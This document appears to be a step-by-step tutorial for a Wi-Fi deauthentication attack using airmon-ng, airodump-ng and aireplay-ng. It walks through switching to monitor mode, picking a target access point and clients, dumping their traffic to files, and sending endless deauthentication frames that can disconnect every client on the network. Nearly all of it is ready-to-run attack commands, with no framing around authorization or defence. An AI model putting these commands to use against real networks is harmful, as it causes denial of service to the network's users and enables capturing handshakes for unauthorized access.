## Steps

Check wlan0 status.
```sh
iwconfig
```

If you see `Mode:Managed`, switch it to Monitor mode.
```sh
sudo airmon-ng start wlan0
```

List available network. You'll find `wlan0mon` instead of `wlan0`.
```sh
sudo airodump-ng wlan0mon
```

Find target BSSID from the list (e.g. BE:FB:E4:24:69:7B).

Now we want to locate the devices that connect to the network.

```sh
sudo airodump-ng -c 6 -w MyTarget -d BE:FB:E4:24:69:7B wlan0mon
```
- -c: channel
- -w: dump filename prefix (airodump dumps several files)
- -d: device MAC address (BSSID)

Note: the command above creates files at the current directory. you may want to choose where you run it.

Then, you will probably see only the network device. Wait for device appears under STATION.

But if nothing appears for the STATION, it's possible no devices are connected to the network.

If you find one, grab the MAC address. We'll start deauthentication.

```sh
sudo aireplay-ng --deauth 0 -a BE:FB:E4:24:69:7B -c 86:40:CB:D5:FA:30 wlan0mon
```
- --deauth 0: Sends infinite deauthentication frames. 100: sends 100 frames.
- -a: Specifies the MAC address of the target access point.
- -c: Specifies the MAC address of the client (optional; if omitted, all connected clients will be targeted).

If you run without specifying the client MAC address (for -c flag), deauth applies to all clients.